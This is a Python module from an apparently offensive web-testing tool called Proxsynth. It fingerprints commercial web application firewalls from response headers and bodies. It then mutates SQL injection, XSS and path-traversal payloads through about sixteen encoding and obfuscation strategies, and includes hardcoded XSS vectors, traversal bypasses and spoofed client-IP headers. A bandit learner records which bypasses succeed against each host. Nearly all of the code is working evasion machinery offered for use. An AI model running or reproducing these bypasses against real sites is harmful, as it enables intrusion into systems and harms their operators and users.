"""
Proxsynth - Adaptive WAF Evasion & Genetic Payload Mutator Engine
Provides multi-strategy payload obfuscation, intelligent WAF signature fingerprinting,
adaptive bandit-driven strategy selection, and persistent WAF profile tracking for
bypassing modern web application firewalls (Cloudflare, AWS WAF, Akamai, ModSecurity, Imperva).
"""

import json
import random
import re
import urllib.parse
from typing import Any, Callable, Dict, List, Optional, Tuple

from backend.database import SessionLocal, WafProfile


WAF_SIGNATURES: Dict[str, Dict[str, Any]] = {
    "Cloudflare": {
        "headers": ["cf-ray", "cf-cache-status", "cf-mitigated", "cf-waf"],
        "body_patterns": [r"cloudflare", r"attention required!\s*\|\s*cloudflare", r"error\s*1020", r"ray\s*id:"],
        "recommendations": [
            "Use Unicode normalization & case alternation",
            "Try HTTP request desync or chunked transfer encoding",
            "Obfuscate SQL keywords with inline comments (/*!50000...*/)",
            "Test origin IP directly to bypass reverse proxy layer"
        ]
    },
    "AWS WAF": {
        "headers": ["x-amzn-requestid", "x-amz-cf-id", "x-amzn-errortype"],
        "body_patterns": [r"aws\s*waf", r"request\s*blocked\s*by\s*security\s*rules", r"x-amzn"],
        "recommendations": [
            "Use URL double encoding (%2520, %2527)",
            "Split payloads across multiple request parameters",
            "Use alternate whitespace (%0a, %09, %0c)"
        ]
    },
    "Akamai": {
        "headers": ["x-akamai-transformed", "x-akamai-request-id", "akamai-grn"],
        "body_patterns": [r"akamai\s*ghost", r"reference\s*#[0-9a-f.]+", r"access\s*denied\s*-\s*akamai"],
        "recommendations": [
            "Utilize HTTP parameter pollution (HPP)",
            "Use hex encoding for string constants (0x...)",
            "Test multipart/form-data encoding instead of application/json"
        ]
    },
    "ModSecurity": {
        "headers": ["mod_security", "modsecurity", "x-mod-security"],
        "body_patterns": [r"mod_security", r"not\s*acceptable.*mod_security", r"web\s*application\s*firewall"],
        "recommendations": [
            "Insert null bytes (%00) before sensitive paths where applicable",
            "Use comment interleaving (/*!--+*/)",
            "Use variable assignment in SQL injection (@a:=...)"
        ]
    },
    "Imperva / Incapsula": {
        "headers": ["x-iinfo", "x-cdn", "x-incap-request-id"],
        "body_patterns": [r"incapsula", r"incident\s*id:[0-9-]+", r"powered\s*by\s*incapsula"],
        "recommendations": [
            "Use case randomization on parameter names and SQL commands",
            "Use HTML entity and Decimal encoding for XSS payloads",
            "Bypass with chunked transfer-encoding"
        ]
    }
}

# Vendor -> default ordered strategy preference. The bandit overrides this ordering
# once empirical success/failure feedback is recorded in WafProfile.stats_json.
VENDOR_DEFAULT_STRATEGIES: Dict[str, List[str]] = {
    "Cloudflare": ["CASE_ALTERNATE", "SQL_COMMENT_BREAK", "JSON_UNICODE", "CHUNKED", "UNICODE_HOMOGLYPH", "DOUBLE_URL_ENCODE"],
    "AWS WAF": ["DOUBLE_URL_ENCODE", "WHITESPACE_TWEAK", "HPP", "JSON_UNICODE", "CASE_ALTERNATE", "MULTIPART_SPLIT"],
    "Akamai": ["HPP", "HEX_ENCODE", "MULTIPART_SPLIT", "CASE_ALTERNATE", "DOUBLE_URL_ENCODE", "PATH_NORMALIZE"],
    "ModSecurity": ["NULL_BYTE", "SQL_COMMENT_BREAK", "WHITESPACE_TWEAK", "CASE_ALTERNATE", "PAYLOAD_SEGMENTATION", "UNICODE_HOMOGLYPH"],
    "Imperva / Incapsula": ["CASE_ALTERNATE", "HTML_ENTITY", "CHUNKED", "JSON_UNICODE", "PAYLOAD_SEGMENTATION", "SQL_COMMENT_BREAK"],
    "UNKNOWN": ["DOUBLE_URL_ENCODE", "CASE_ALTERNATE", "SQL_COMMENT_BREAK", "WHITESPACE_TWEAK", "NULL_BYTE", "JSON_UNICODE"],
}

# Generic (vendor-independent) strategies emitted by mutate_payload(strategy="ALL")
ALL_STRATEGIES: List[str] = [
    "UNICODE_HOMOGLYPH", "JSON_UNICODE", "CHUNKED", "DOUBLE_URL_ENCODE",
    "CASE_ALTERNATE", "SQL_COMMENT_BREAK", "WHITESPACE_TWEAK", "NULL_BYTE",
    "HPP", "HTML_ENTITY", "HEX_ENCODE", "PATH_NORMALIZE", "PAYLOAD_SEGMENTATION",
    "OVERLONG_UTF8", "MULTIPART_SPLIT", "BASE64_WRAP",
]


# ---------------------------------------------------------------------------
# Strategy primitive helpers
# ---------------------------------------------------------------------------

def _alternate_case(text: str) -> str:
    return "".join(c.upper() if i % 2 == 0 else c.lower() for i, c in enumerate(text))


def _toggle_keyword_case(text: str, keywords: str) -> str:
    kw_re = re.compile(r"\b(" + keywords + r")\b", re.IGNORECASE)
    return kw_re.sub(lambda m: _alternate_case(m.group(0)), text)


_HOMOGLYPHS = {
    'S': '\uFF33', 'E': '\u0415', 'L': '\uFF2C', 'C': '\u0421', 'T': '\uFF34',
    'F': '\uFF26', 'R': '\uFF32', 'O': '\u041E', 'M': '\uFF2D', 'U': '\uFF35',
    'N': '\uFF2E', 'I': '\u0406', "'": '\uFF07', " ": "\u3000",
    's': '\uFF53', 'e': '\u0435', 'l': '\uFF4C', 'c': '\u0441', 't': '\uFF54',
    'f': '\uFF46', 'r': '\uFF52', 'o': '\u043E', 'm': '\uFF4D', 'u': '\uFF55',
    'n': '\uFF4E', 'i': '\u0456'
}

_SQL_KEYWORDS = "SELECT|UNION|ALL|FROM|WHERE|AND|OR|SLEEP|BENCHMARK|ORDER BY|INSERT|UPDATE|DELETE|DROP|EXEC"
_XSS_KEYWORDS = "script|alert|onload|onerror|eval|document|cookie|svg|iframe|img|prompt"


def _html_entity_encode(text: str) -> str:
    return "".join(f"&#{ord(c)};" for c in text)


def _double_url_encode(text: str) -> str:
    return urllib.parse.quote(urllib.parse.quote(text, safe=""), safe="")


def _overlong_utf8(text: str) -> str:
    # Classic overlong-style substitution for ASCII special chars (best-effort
    # representation; accepted by some lenient decoders / legacy parsers).
    mapping = {".": "%c0%ae", "/": "%c0%af", "'": "%c0%a7", '"': "%c0%a2", "<": "%c0%bc", ">": "%c0%be"}
    return "".join(mapping.get(c, c) for c in text)


def _apply_strategy(strategy: str, payload: str, vuln_type: str) -> Optional[Dict[str, Any]]:
    """Returns a single mutation dict {name, strategy, description, payload, headers} or None."""
    s = strategy.upper()
    v = (vuln_type or "SQLI").upper()

    if s in ("UNICODE_HOMOGLYPH", "UNICODE", "HOMOGLYPH"):
        out = "".join(_HOMOGLYPHS.get(c, c) for c in payload)
        return {"name": "Unicode Homoglyph Obfuscation", "strategy": s,
                "description": "Substitutes ASCII keywords with unicode/Cyrillic homoglyphs normalized by backend runtimes",
                "payload": out, "headers": {}}

    if s in ("JSON_UNICODE", "JSON_ESCAPE", "JSON"):
        out = "".join(f"\\u{ord(c):04x}" if not c.isalnum() else c for c in payload)
        return {"name": "JSON Unicode Escape", "strategy": "JSON_UNICODE",
                "description": "Encodes special characters and quotes into 6-character \\u00XX hex literals",
                "payload": out, "headers": {}}

    if s in ("CHUNKED", "CHUNK", "TRANSFER_ENCODING"):
        chunk_size = 3
        chunks = [payload[i:i + chunk_size] for i in range(0, len(payload), chunk_size)]
        chunked_body = "".join([f"{len(c):x}\r\n{c}\r\n" for c in chunks]) + "0\r\n\r\n"
        return {"name": "Chunked Transfer Encoding Split", "strategy": "CHUNKED",
                "description": "Splits payload into HTTP chunked fragments with hex chunk lengths",
                "payload": chunked_body, "headers": {"Transfer-Encoding": "chunked"}}

    if s == "DOUBLE_URL_ENCODE":
        return {"name": "Double URL Encoding", "strategy": s,
                "description": "URL-encodes the payload twice (%2527, %2520)",
                "payload": _double_url_encode(payload), "headers": {}}

    if s in ("CASE_ALTERNATE", "CASE_FLIP", "CASE"):
        kw = _SQL_KEYWORDS if "SQL" in v else (_XSS_KEYWORDS if "XSS" in v else _SQL_KEYWORDS + "|" + _XSS_KEYWORDS)
        out = _toggle_keyword_case(payload, kw)
        if out == payload:
            out = _alternate_case(payload)
        return {"name": "Case Alternation", "strategy": "CASE_ALTERNATE",
                "description": "Alternates uppercase and lowercase across sensitive tokens",
                "payload": out, "headers": {}}

    if s in ("SQL_COMMENT_BREAK", "COMMENT_SPLIT"):
        out = re.sub(r'\s+', '/**/', payload)
        return {"name": "Comment Interleaving", "strategy": "SQL_COMMENT_BREAK",
                "description": "Replaces whitespace with inline SQL comment markers (/**/)",
                "payload": out, "headers": {}}

    if s == "SQL_VERSION_COMMENT":
        out = re.sub(r'\b(SELECT|UNION|FROM|WHERE|OR|AND)\b', r'/*!50000\1*/', payload, flags=re.IGNORECASE)
        return {"name": "MySQL Version Comment Obfuscation", "strategy": s,
                "description": "Wraps critical SQL keywords inside /*!50000...*/ blocks",
                "payload": out, "headers": {}}

    if s in ("WHITESPACE_TWEAK", "WHITESPACE"):
        out = re.sub(r'\s+', '%0a', payload)
        return {"name": "URL Linefeed Whitespace", "strategy": "WHITESPACE_TWEAK",
                "description": "Replaces spaces with encoded newline (%0a)",
                "payload": out, "headers": {}}

    if s in ("NULL_BYTE", "NULL"):
        return {"name": "Null Byte Injection", "strategy": "NULL_BYTE",
                "description": "Prefixes payload with a URL-encoded null byte (%00)",
                "payload": f"%00{payload}", "headers": {}}

    if s == "HPP":
        return {"name": "HTTP Parameter Pollution", "strategy": "HPP",
                "description": "Duplicates the payload parameter with a decoy benign value to confuse parser precedence",
                "payload": payload, "headers": {"X-Parameter-Pollution": "dup"},
                "hpp_note": "Send parameter twice: benign value first, payload second"}

    if s == "HTML_ENTITY":
        out = _html_entity_encode(payload)
        return {"name": "HTML Decimal Entity", "strategy": "HTML_ENTITY",
                "description": "Encodes payload characters as decimal HTML entities",
                "payload": out, "headers": {}}

    if s == "HEX_ENCODE":
        out = "0x" + payload.encode("utf-8").hex()
        return {"name": "Hex String Encoding", "strategy": "HEX_ENCODE",
                "description": "Encodes the payload as a hexadecimal string literal (0x...)",
                "payload": out, "headers": {}}

    if s == "PATH_NORMALIZE":
        out = payload.replace("/", "%2f").replace(".", "%2e").replace("\\", "%5c")
        return {"name": "Path Normalization Encoding", "strategy": "PATH_NORMALIZE",
                "description": "Encodes path separators and dots to bypass normalization filters",
                "payload": out, "headers": {}}

    if s == "PAYLOAD_SEGMENTATION":
        mid = max(1, len(payload) // 2)
        return {"name": "Payload Segmentation", "strategy": "PAYLOAD_SEGMENTATION",
                "description": "Splits payload into two fragments to defeat single-parameter regex matching",
                "payload": payload[:mid] + "%23" + payload[mid:], "headers": {}}

    if s == "OVERLONG_UTF8":
        return {"name": "Overlong UTF-8 Encoding", "strategy": "OVERLONG_UTF8",
                "description": "Encodes special ASCII chars using overlong UTF-8 byte sequences",
                "payload": _overlong_utf8(payload), "headers": {}}

    if s == "MULTIPART_SPLIT":
        return {"name": "Multipart Form Data Split", "strategy": "MULTIPART_SPLIT",
                "description": "Suggests resending payload as multipart/form-data to bypass JSON body inspection",
                "payload": payload, "headers": {"Content-Type": "multipart/form-data; boundary=----proxsynth"}}

    if s == "BASE64_WRAP":
        import base64
        b64 = base64.b64encode(payload.encode("utf-8")).decode("ascii")
        return {"name": "Base64 Wrap", "strategy": "BASE64_WRAP",
                "description": "Base64-encodes the payload for wrappers that decode before use",
                "payload": b64, "headers": {}}

    return None


def analyze_waf_response(
    status_code: int,
    headers: Dict[str, Any],
    body: str = ""
) -> Dict[str, Any]:
    """Fingerprints active WAF vendor from response status, headers, and body patterns."""
    headers_lower = {str(k).lower(): str(v).lower() for k, v in (headers or {}).items()}
    body_lower = (body or "").lower()

    detected_wafs = []

    for vendor, data in WAF_SIGNATURES.items():
        matched = False
        matched_indicators = []

        for h in data["headers"]:
            if h in headers_lower:
                matched = True
                matched_indicators.append(f"Header: {h}")

        for pattern in data["body_patterns"]:
            if re.search(pattern, body_lower):
                matched = True
                matched_indicators.append(f"Body signature: {pattern}")

        if matched:
            detected_wafs.append({
                "vendor": vendor,
                "confidence": "HIGH" if len(matched_indicators) > 1 else "MEDIUM",
                "matched_indicators": matched_indicators,
                "recommendations": data["recommendations"],
                "default_strategies": VENDOR_DEFAULT_STRATEGIES.get(vendor, VENDOR_DEFAULT_STRATEGIES["UNKNOWN"])
            })

    is_blocked = (status_code in [403, 406, 429, 503]) and (bool(detected_wafs) or len(body) < 1000)

    return {
        "waf_detected": len(detected_wafs) > 0,
        "is_blocked_response": is_blocked,
        "vendors": detected_wafs,
        "summary": (
            f"Detected {len(detected_wafs)} active WAF signature(s): {', '.join([w['vendor'] for w in detected_wafs])}"
            if detected_wafs else "No known commercial WAF signatures definitively matched"
        )
    }


def mutate_payload(
    raw_payload: str,
    vuln_type: str = "SQLI",
    strategy: str = "ALL"
) -> Dict[str, Any]:
    """Generates multiple obfuscated, evasive mutations for a raw payload based on vulnerability type and strategy."""
    clean_payload = (raw_payload or "").strip()
    vuln_upper = (vuln_type or "SQLI").upper()
    strat_upper = (strategy or "ALL").upper()

    mutations: List[Dict[str, Any]] = []

    if strat_upper in ("ALL", ""):
        strategies = list(ALL_STRATEGIES)
    else:
        strategies = [s.strip() for s in strat_upper.split(",") if s.strip()]

    for strat in strategies:
        mut = _apply_strategy(strat, clean_payload, vuln_upper)
        if mut:
            mutations.append(mut)

    # Vulnerability-specific high-value vectors (only in ALL mode)
    if strat_upper in ("ALL", ""):
        if "SQL" in vuln_upper:
            mut = _apply_strategy("SQL_VERSION_COMMENT", clean_payload, vuln_upper)
            if mut:
                mutations.append(mut)
        elif "XSS" in vuln_upper:
            mutations.append({
                "name": "SVG Onload Vector", "strategy": "XSS_VECTOR",
                "description": "Bypasses standard <script> tag filters via SVG onload",
                "payload": "<svg/onload=eval(atob('YWxlcnQoMSk='))>", "headers": {}
            })
            mutations.append({
                "name": "Img Error Vector", "strategy": "XSS_VECTOR",
                "description": "Executes payload inside image onerror event",
                "payload": "<img src=x onerror=this.src='data:image/png;base64,';alert(1)>", "headers": {}
            })
        elif "TRAVERSAL" in vuln_upper or "LFI" in vuln_upper:
            mutations.append({
                "name": "Nested Traversal Stripping Bypass", "strategy": "TRAVERSAL_NESTED",
                "description": "Bypasses non-recursive '../' sanitization filters",
                "payload": clean_payload.replace("../", "....//").replace("..\\", "....\\\\"), "headers": {}
            })
            mutations.append({
                "name": "16-bit Unicode Bypass", "strategy": "TRAVERSAL_UNICODE",
                "description": "Encodes characters using 16-bit wide Unicode representations",
                "payload": clean_payload.replace("..", "%u002e%u002e").replace("/", "%u2215"), "headers": {}
            })

    header_spoofs = {
        "X-Forwarded-For": "127.0.0.1",
        "X-Originating-IP": "127.0.0.1",
        "X-Remote-IP": "127.0.0.1",
        "X-Remote-Addr": "127.0.0.1",
        "X-Client-IP": "127.0.0.1",
        "X-Custom-IP-Authorization": "127.0.0.1"
    }

    return {
        "raw_payload": clean_payload,
        "vuln_type": vuln_upper,
        "mutation_count": len(mutations),
        "mutations": mutations,
        "evasion_headers": header_spoofs
    }


def generate_evasion_headers(target_host: Optional[str] = None) -> Dict[str, str]:
    """Generates dynamic headers for bypassing IP-based and client-fingerprint WAF restrictions."""
    from backend.user_agents import get_random_user_agent
    spoof_ips = ["127.0.0.1", "10.0.0.1", "172.16.0.1", "192.168.1.1"]
    chosen_ip = random.choice(spoof_ips)
    headers = {
        "User-Agent": get_random_user_agent(),
        "X-Forwarded-For": chosen_ip,
        "X-Real-IP": chosen_ip,
        "X-Client-IP": chosen_ip,
        "X-Originating-IP": chosen_ip,
        "True-Client-IP": chosen_ip,
        "X-Custom-IP-Authorization": "127.0.0.1"
    }
    if target_host:
        headers["X-Forwarded-Host"] = target_host
    return headers


# ---------------------------------------------------------------------------
# Adaptive bandit selection + persistent WAF profile
# ---------------------------------------------------------------------------

def _bandit_score(stats_for_strategy: Dict[str, int], total_attempts: int) -> float:
    """Thompson-style optimistic score from successes/failures (Beta posterior mean + exploration bonus)."""
    successes = int(stats_for_strategy.get("successes", 0))
    failures = int(stats_for_strategy.get("failures", 0))
    attempts = successes + failures
    if attempts == 0:
        return 0.6  # neutral optimistic prior for exploration, outranked by proven winning strategy
    mean = (successes + 1.0) / (attempts + 2.0)
    exploration = (1.0 / (attempts + 1.0)) * 0.25
    return mean + exploration


def select_bypass_strategy(
    profile: Optional[Dict[str, Any]],
    vuln_type: str = "SQLI",
    top_k: int = 3
) -> List[str]:
    """
    Selects the top-k evasion strategies for a vuln_type given a WAF profile dict
    (as returned by get_waf_profile). Uses empirical bandit scores when available,
    otherwise falls back to vendor default ordering.
    """
    vuln_key = (vuln_type or "SQLI").upper()
    vendor = (profile or {}).get("vendor") or "UNKNOWN"
    defaults = VENDOR_DEFAULT_STRATEGIES.get(vendor, VENDOR_DEFAULT_STRATEGIES["UNKNOWN"])
    stats = (profile or {}).get("stats", {}) or {}
    vstats = stats.get(vuln_key, {}) or {}

    candidates = list(dict.fromkeys(defaults + ALL_STRATEGIES))
    if not vstats:
        return candidates[:top_k]

    scored = sorted(candidates, key=lambda s: _bandit_score(vstats.get(s, {}), 0), reverse=True)
    return scored[:top_k]


def _concrete_project(project: Optional[str]) -> str:
    p = (project or "default").strip().lower()
    if p in ("", "all", "*", "any", "global"):
        return "default"
    return p


def record_bypass_outcome(
    project: str,
    host: str,
    vendor: str,
    vuln_type: str,
    strategy: str,
    success: bool
) -> Dict[str, Any]:
    """Persists a single bandit feedback observation into the WafProfile row (upsert)."""
    clean_proj = _concrete_project(project)
    clean_host = (host or "").strip().lower()
    clean_vendor = vendor or "UNKNOWN"
    vuln_key = (vuln_type or "SQLI").upper()
    strat_key = (strategy or "UNKNOWN").upper()

    db = SessionLocal()
    try:
        profile = db.query(WafProfile).filter(
            WafProfile.project == clean_proj,
            WafProfile.host == clean_host
        ).first()
        if not profile:
            profile = WafProfile(project=clean_proj, host=clean_host, vendor=clean_vendor)
            db.add(profile)
            db.flush()

        profile.vendor = clean_vendor
        profile.detection_count = (profile.detection_count or 0) + 1

        stats = profile.get_stats()
        vstats = stats.setdefault(vuln_key, {})
        sstats = vstats.setdefault(strat_key, {"successes": 0, "failures": 0})
        if success:
            sstats["successes"] = int(sstats.get("successes", 0)) + 1
        else:
            sstats["failures"] = int(sstats.get("failures", 0)) + 1

        profile.set_stats(stats)
        if clean_vendor in WAF_SIGNATURES:
            profile.recommendations_json = json.dumps(WAF_SIGNATURES[clean_vendor]["recommendations"])
        db.commit()
        db.refresh(profile)
        return profile.to_dict()
    except Exception as ex:
        db.rollback()
        return {"error": str(ex)}
    finally:
        db.close()


def get_waf_profile(project: str = "default", host: str = "") -> Optional[Dict[str, Any]]:
    """Retrieves the persisted WAF profile for a project/host pair."""
    clean_proj = _concrete_project(project)
    clean_host = (host or "").strip().lower()
    db = SessionLocal()
    try:
        q = db.query(WafProfile).filter(WafProfile.project == clean_proj)
        if clean_host:
            q = q.filter(WafProfile.host == clean_host)
        profile = q.order_by(WafProfile.updated_at.desc()).first()
        return profile.to_dict() if profile else None
    finally:
        db.close()


def get_best_strategies(project: str, host: str, vuln_type: str, top_k: int = 3) -> List[str]:
    """Convenience wrapper: profile lookup + select_bypass_strategy."""
    profile = get_waf_profile(project=project, host=host)
    return select_bypass_strategy(profile, vuln_type=vuln_type, top_k=top_k)
